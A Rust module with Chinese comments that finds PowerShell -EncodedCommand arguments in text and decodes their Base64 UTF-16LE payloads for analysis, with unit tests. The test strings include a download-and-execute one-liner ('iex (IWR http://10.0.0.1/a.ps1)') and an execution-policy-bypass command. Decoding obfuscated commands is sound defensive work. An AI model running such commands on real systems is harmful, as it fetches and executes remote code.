//! PowerShell -EncodedCommand 解码：Base64 → UTF-16LE，纯离线纯函数。
//! 真实案例实证（docs/NAEN-BDC_加密命令解密_20260819以后.xlsx）：即标准编码、
//! 无自定义密钥/IV，可完全离线还原（含中文，UTF-16LE 码对）。

const MAX_INPUT: usize = 1024 * 1024; // 扫描输入上限
const MAX_DECODED: usize = 64 * 1024; // 单条解码输出上限（超出截断）

/// 一条命中的密文及其明文
pub struct Decoded {
    pub encoded: String,
    pub decoded: String,
}

/// 扫描文本中全部 -EncodedCommand 密文并解码（校验不通过的候选自动丢弃）
pub fn scan(text: &str) -> Vec<Decoded> {
    if text.len() > MAX_INPUT {
        return Vec::new();
    }
    let re = command_re();
    let mut out: Vec<Decoded> = Vec::new();
    // P3：已见编码串用 HashSet（原线性 contains 在重复载荷下 O(n²)）
    let mut seen: std::collections::HashSet<&str> = std::collections::HashSet::new();
    for cap in re.captures_iter(text) {
        let enc = cap.get(1).map(|m| m.as_str()).unwrap_or_default();
        if !seen.insert(enc) {
            continue;
        }
        if let Some(decoded) = decode_cipher(enc) {
            out.push(Decoded { encoded: enc.to_string(), decoded });
        }
    }
    out
}

/// 解码文本中第一条密文（工具面板 / 事件行解码用）
pub fn decode_first(text: &str) -> Option<Decoded> {
    scan(text).into_iter().next()
}

/// PowerShell 命令行特征：-EncodedCommand / -enc / -e 后跟（可带引号的）Base64 串。
/// `-erroraction` 等参数因选项名后无空白不会命中。
fn command_re() -> regex::Regex {
    // 密文最短 8 字符，过滤 -e 短参数后的普通单词误报
    regex::Regex::new(r#"(?i)-e(?:ncodedcommand|nc)?\s+"?([A-Za-z0-9+/=]{8,})"#)
        .expect("encodedcommand 正则")
}

/// Base64 → UTF-16LE。容错缺省 padding；结果需大体可读才算命中
fn decode_cipher(enc: &str) -> Option<String> {
    let mut s = enc.to_string();
    match s.len() % 4 {
        2 => s.push_str("=="),
        3 => s.push('='),
        0 => {}
        _ => return None, // 长度模 4 余 1 非法
    }
    let bytes = b64_decode(&s)?;
    if bytes.len() < 4 {
        return None;
    }
    let units: Vec<u16> = bytes
        .chunks_exact(2)
        .map(|c| u16::from_le_bytes([c[0], c[1]]))
        .collect();
    let text = String::from_utf16_lossy(&units);
    // 可读性校验：控制字符（保留 \t\n\r）与替换符占比过高 → 判为非 UTF-16LE 文本
    let bad = text
        .chars()
        .filter(|c| {
            (*c == '\u{fffd}') || (*c < ' ' && *c != '\t' && *c != '\n' && *c != '\r')
        })
        .count();
    if text.is_empty() || bad * 5 > text.chars().count() {
        return None;
    }
    Some(truncate(&text))
}

fn truncate(text: &str) -> String {
    if text.chars().count() <= MAX_DECODED {
        return text.to_string();
    }
    let head: String = text.chars().take(MAX_DECODED).collect();
    format!("{head}\n…（解码输出超长已截断）")
}

const B64_TABLE: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

/// 标准 Base64 解码（输入需已补齐 padding；非法字符返回 None）
fn b64_decode(s: &str) -> Option<Vec<u8>> {
    let bytes: Vec<u8> = s.bytes().filter(|b| *b != b'=').collect();
    let mut out = Vec::with_capacity(bytes.len() * 3 / 4);
    for chunk in bytes.chunks(4) {
        let vals: Vec<u8> = chunk
            .iter()
            .map(|b| B64_TABLE.iter().position(|t| *t == *b).map(|i| i as u8))
            .collect::<Option<Vec<u8>>>()?;
        let acc = match vals.len() {
            4 => ((vals[0] as u32) << 18) | ((vals[1] as u32) << 12) | ((vals[2] as u32) << 6) | vals[3] as u32,
            3 => ((vals[0] as u32) << 18) | ((vals[1] as u32) << 12) | ((vals[2] as u32) << 6),
            2 => ((vals[0] as u32) << 18) | ((vals[1] as u32) << 12),
            _ => return None,
        };
        out.push((acc >> 16) as u8);
        if vals.len() >= 3 {
            out.push((acc >> 8) as u8);
        }
        if vals.len() == 4 {
            out.push(acc as u8);
        }
    }
    Some(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 测试用编码器（UTF-16LE → Base64），与解码器互为逆运算
    fn b64_encode_utf16(text: &str) -> String {
        let bytes: Vec<u8> = text.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let mut acc: u32 = 0;
            acc |= (chunk[0] as u32) << 16;
            if chunk.len() > 1 {
                acc |= (chunk[1] as u32) << 8;
            }
            if chunk.len() > 2 {
                acc |= chunk[2] as u32;
            }
            out.push(B64_TABLE[(acc >> 18) as usize & 63] as char);
            out.push(B64_TABLE[(acc >> 12) as usize & 63] as char);
            out.push(if chunk.len() > 1 { B64_TABLE[(acc >> 6) as usize & 63] as char } else { '=' });
            out.push(if chunk.len() > 2 { B64_TABLE[acc as usize & 63] as char } else { '=' });
        }
        out
    }

    #[test]
    fn roundtrip_ascii_and_cjk() {
        for text in ["whoami", "iex (IWR http://10.0.0.1/a.ps1)", "搜索域名与解析记录"] {
            let b64 = b64_encode_utf16(text);
            let d = decode_first(&format!("powershell -encodedcommand {b64}"))
                .unwrap_or_else(|| panic!("应命中: {text}"));
            assert_eq!(d.decoded, text);
        }
    }

    #[test]
    fn short_forms_and_quotes() {
        let b64 = b64_encode_utf16("Get-Process");
        assert!(decode_first(&format!("powershell -enc {b64}")).is_some(), "-enc 简写");
        assert!(decode_first(&format!("pwsh -e {b64}")).is_some(), "-e 简写");
        assert!(decode_first(&format!("powershell -encodedcommand \"{b64}\"")).is_some(), "带引号");
    }

    #[test]
    fn no_false_positive_on_other_flags() {
        assert!(decode_first("powershell -erroraction silently-continue -file a.ps1").is_none());
        assert!(decode_first("powershell -executionpolicy bypass -command whoami").is_none());
    }

    #[test]
    fn garbage_cipher_rejected() {
        // 合法 base64 字符但解码后不可读 → 丢弃
        assert!(decode_first("tool -e AAAAAAAAAA=").is_none());
    }

    #[test]
    fn long_output_truncated() {
        let long = "A".repeat(100_000);
        let b64 = b64_encode_utf16(&long);
        let d = decode_first(&format!("x -enc {b64}")).expect("应命中");
        assert!(d.decoded.contains("已截断"));
        assert!(d.decoded.chars().count() < 70_000);
    }

    #[test]
    fn scan_finds_multiple_and_dedup() {
        let a = b64_encode_utf16("command-a");
        let b = b64_encode_utf16("command-b");
        let text = format!("run -enc {a}; run -enc {a}; run -encodedcommand {b}");
        let hits = scan(&text);
        assert_eq!(hits.len(), 2, "同密文去重后应剩 2 条");
        assert_eq!(hits[0].decoded, "command-a");
        assert_eq!(hits[1].decoded, "command-b");
    }
}
